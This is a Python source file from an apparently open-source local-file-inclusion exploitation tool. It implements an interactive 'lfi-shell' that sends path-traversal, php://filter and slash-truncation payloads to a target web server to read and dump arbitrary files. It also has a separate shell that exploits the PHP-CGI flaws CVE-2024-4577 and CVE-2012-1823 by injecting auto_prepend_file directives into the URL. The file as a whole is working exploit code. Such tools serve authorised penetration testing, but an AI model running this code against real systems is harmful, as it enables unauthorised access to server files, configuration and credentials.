# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import base64
import os
import re
from lib.logger import ANSIColors, ask_question, formatted_size, http_code_status
from lib.tamper import apply_tampers
from lib.techniques.base import combine_injection


def _compact_payload(payload):
    """Compress long repeated characters for display."""
    def _replace(m):
        char = m.group(1)
        count = len(m.group(0))
        return f" + '{char}' * {count} + "
    result = re.sub(r'([\\/.])\1{19,}', _replace, payload)
    if result.startswith(' + '):
        result = result[3:]
    return result


def show_findings(result):
    """Display the scan findings summary."""
    findings = result.findings
    if not findings:
        return

    print(
        '---\n'
        f"Parameter: {findings[0].param_name} ({findings[0].http_method})"
    )
    for i, f in enumerate(findings):
        depth_info = f" - {f.move} Traversal depth" if f.technique_type == 'relative path' and f.move else ''
        print(f"    Type: {f.technique_type}{depth_info}")
        print(f"    Payload: {_compact_payload(f.payload)}")
        if i < len(findings) - 1:
            print()
    print('---')
    print(f"web server operating system: {result.os_banner}")
    print(f"web application technology: {result.app_banner}")


def run_lfi_shell(config, http_client, result):
    """Interactive LFI shell for file enumeration."""
    findings = result.findings
    if not findings:
        return

    # Sort findings by priority: absolute path > relative path > php://filter
    priority = {'absolute path': 1, 'relative path': 2, 'php://filter wrapper': 3}
    findings.sort(key=lambda f: priority.get(f.technique_type, 99))

    # Let user choose technique if multiple
    chosen = findings[0]
    if len(findings) > 1:
        question = "Which path traversal technique should be used?\n"
        question += f"[1] {findings[0].technique_type} (default)\n"
        for i in range(1, len(findings)):
            question += f"[{i + 1}] {findings[i].technique_type}\n"
        question += "> "
        choices = [str(i) for i in range(1, len(findings) + 1)]
        answer = ask_question(question, choices, '1',
                              batch=config.batch, answers=config.answers)
        chosen = findings[int(answer) - 1]

    # CGI techniques bypass normal injection — handle separately
    is_cgi = chosen.technique_type in (
        'CVE-2024-4577 (PHP CGI)', 'CVE-2012-1823 (PHP CGI)')

    if is_cgi:
        _run_cgi_shell(config, http_client, chosen)
        return

    # Get injection parts and index
    if chosen.param_name.startswith('#') and chosen.param_name.endswith('*'):
        # Manual marker: '#1*' -> index 0
        parts, _ = config.target.get_injection_points(chosen.http_method)
        inject_idx = int(chosen.param_name[1:-1]) - 1
    else:
        # Auto-detected param name: rebuild parts from auto_inject_points
        inject_idx = 0
        parts = None
        for pname, pparts, pidx in config.target.auto_inject_points(chosen.http_method):
            if pname == chosen.param_name:
                parts, inject_idx = pparts, pidx
                break
        if parts is None:
            config.logger.warning("Could not locate injection point for lfi-shell.")
            return

    # Build path prefix based on technique
    path_prefix = ''
    b64_decode = False
    st_slash_count = 0

    if chosen.technique_type == 'relative path':
        match = re.match(r'^(?:\.\./)+', chosen.payload)
        path_prefix = match.group(0) if match else '../' * chosen.move

    elif chosen.technique_type == 'php://filter wrapper':
        question = "Whether to use the default Base64 encoding filter? [Y/n] "
        answer = ask_question(question, ['Y', 'n'], 'Y',
                              batch=config.batch, answers=config.answers)
        if answer != 'Y':
            custom_filter = input(
                f"{ANSIColors.BOLD}Enter a filter (e.g., 'convert.base64-encode'): {ANSIColors.RESET}")
            path_prefix = f'php://filter/{custom_filter}/resource='
            if 'base64' in custom_filter.lower():
                b64_decode = True
        else:
            path_prefix = 'php://filter/convert.base64-encode/resource='
            b64_decode = True

    elif chosen.technique_type.startswith('path truncation'):
        m = re.search(r'\((\d+) slashes\)', chosen.technique_type)
        if m:
            st_slash_count = int(m.group(1))

    suffix_ext = config.suffix_ext

    if not config.detect_prefix and not config.detect_suffix:
        config.logger.warning(
            "Detected that '--detect-prefix' or '--detect-suffix' are not set; "
            "by default, the entire webpage content will be captured.")

    if suffix_ext:
        config.logger.info(
            f"suffix-ext mode: include() appends '{suffix_ext}', "
            f"paths will be adjusted automatically")

    config.logger.info("To quit type 'x' or 'q' and press ENTER")

    while True:
        user_input = input('lfi-shell> ')
        if user_input in ('x', 'q'):
            return

        encoded_input = user_input.replace(' ', '%20')

        # Strip forced suffix so include() re-appends it
        if suffix_ext and encoded_input.endswith(suffix_ext):
            encoded_input = encoded_input[:-len(suffix_ext)]

        # Build the payload based on technique
        if chosen.technique_type == 'relative path':
            if encoded_input.startswith('/'):
                encoded_input = encoded_input[1:]
            elif re.match(r'^[A-Za-z]:[\\/]', encoded_input):
                encoded_input = re.sub(r'^[A-Za-z]:[\\/]', '', encoded_input)
            payload = f"{path_prefix}{encoded_input}"
        elif chosen.technique_type == 'php://filter wrapper':
            payload = f"{path_prefix}{encoded_input}"
        elif st_slash_count:
            payload = _pad_st_path(encoded_input, st_slash_count,
                                   config.os_type)
        else:
            payload = encoded_input

        # CVE-2024-4577 quoting
        if 'php-cgi/php-cgi.exe?%AD' in config.target.parsed_url.full_url:
            payload = f'%22{payload}%22'

        payload = config.prefix + payload + config.suffix
        payload = apply_tampers(config.tamper_names, payload)
        test_case = combine_injection(payload, inject_idx, parts)
        config.logger.payload(test_case)

        if chosen.http_method == 'GET':
            resp = http_client.send_request(url_override=test_case)
        else:
            resp = http_client.send_request(post_override=test_case)

        if resp == '':
            config.logger.warning(
                "Request failed. Please check if the network is stable or "
                "if it was blocked by WAF protection.", bold=True)
            continue
        if resp == 'Q':
            return

        if resp.status_code != 200:
            config.logger.debug(f'got the http code : {http_code_status(resp.status_code)}')

        match_res = _extract_content(
            resp.body, pre=config.detect_prefix, suf=config.detect_suffix)

        if match_res:
            content = match_res[0]
            if b64_decode and content:
                try:
                    content = base64.b64decode(content).decode(
                        errors='replace')
                except Exception:
                    config.logger.debug(
                        "base64 decode failed, showing raw output")
            config.logger.debug(f"The size of file '{user_input}' is {formatted_size(content)}.")
            if len(content) == 0:
                config.logger.warning(
                    'Detected file size is 0, the file may not exist or access is denied.')

            if config.dump:
                _dump_file(config.target.parsed_url.domain, user_input, content)
            else:
                print(f"[*] '{user_input}' output:\n{content}\n")
        else:
            config.logger.warning(
                'Defined prefix/suffix not found in the page, no output matched.')


def _run_cgi_shell(config, http_client, chosen):
    """LFI shell for CVE-2012-1823 / CVE-2024-4577 techniques."""
    target = config.target.parsed_url
    extra = chosen.extra or {}
    directive = extra.get('include_directive', 'auto_prepend_file')
    first_d = extra.get('soft_hyphen_prefix', '-d')
    cgi_path = extra.get('cgi_path', '')

    if chosen.technique_type == 'CVE-2024-4577 (PHP CGI)':
        base_url = f'{target.protocol}://{target.netloc}{cgi_path}'
    else:
        base_url = f'{target.protocol}://{target.netloc}{target.uri}'

    if not config.detect_prefix and not config.detect_suffix:
        config.logger.warning(
            "Detected that '--detect-prefix' or '--detect-suffix' are not set; "
            "by default, the entire webpage content will be captured.")

    config.logger.info("To quit type 'x' or 'q' and press ENTER")

    while True:
        user_input = input('lfi-shell> ')
        if user_input in ('x', 'q'):
            return

        file_path = user_input.replace(' ', '%20')
        query = (f'{first_d}+cgi.force_redirect%3d0'
                 f'+-d+cgi.redirect_status_env'
                 f'+-d+{directive}%3d{file_path}')
        exploit_url = f'{base_url}?{query}'

        config.logger.payload(exploit_url)
        resp = http_client.send_request(url_override=exploit_url)

        if resp == '':
            config.logger.warning(
                "Request failed. Please check if the network is stable or "
                "if it was blocked by WAF protection.", bold=True)
            continue
        if resp == 'Q':
            return

        if resp.status_code != 200:
            config.logger.debug(
                f'got the http code : {http_code_status(resp.status_code)}')

        match_res = _extract_content(
            resp.body, pre=config.detect_prefix, suf=config.detect_suffix)

        if match_res:
            content = match_res[0]
            config.logger.debug(
                f"The size of file '{user_input}' is "
                f"{formatted_size(content)}.")
            if len(content) == 0:
                config.logger.warning(
                    'Detected file size is 0, the file may not exist '
                    'or access is denied.')

            if config.dump:
                _dump_file(config.target.parsed_url.domain,
                           user_input, content)
            else:
                print(f"[*] '{user_input}' output:\n{content}\n")
        else:
            config.logger.warning(
                'Defined prefix/suffix not found in the page, '
                'no output matched.')


def _pad_st_path(path, slash_count, os_type):
    """Pad a path with repeated slashes for suffix truncation.

    The total character count must match the slash_count that worked
    during scanning.  Slashes are inserted at the first path separator.
    """
    sep_pos = path.find('/')
    bs_pos = path.find('\\')
    if bs_pos != -1 and (sep_pos == -1 or bs_pos < sep_pos):
        idx, sep = bs_pos, '\\'
    elif sep_pos != -1:
        idx, sep = sep_pos, '/'
    else:
        if os_type == 'windows':
            return path + '\\' * slash_count
        return path + '/' * slash_count

    before = path[:idx]
    after = path[idx + 1:]
    pad_needed = slash_count - len(before) - len(after)
    if pad_needed < 1:
        pad_needed = slash_count
    return before + sep * pad_needed + after


def _extract_content(data, pre='', suf=''):
    if not pre and not suf:
        return [data]
    if not pre:
        pattern = rf"^(.*?){re.escape(suf)}"
    elif not suf:
        pattern = rf"{re.escape(pre)}(.*?)$"
    else:
        pattern = rf"{re.escape(pre)}(.*?){re.escape(suf)}"
    return re.findall(pattern, data, flags=re.DOTALL)


def _dump_file(domain, filename, content):
    dump_dir = os.path.join('.saves', domain, 'dump')
    os.makedirs(dump_dir, exist_ok=True)
    safe_name = _sanitize_filename(filename)
    path = os.path.join(dump_dir, safe_name)
    with open(path, 'w', encoding='utf-8') as f:
        f.write(content)
    print(f'File {filename} has been downloaded to')
    print(f'[*] {path}\n')


def _sanitize_filename(filename):
    return re.sub(r'[\/:*?"<>|]', '_', filename)
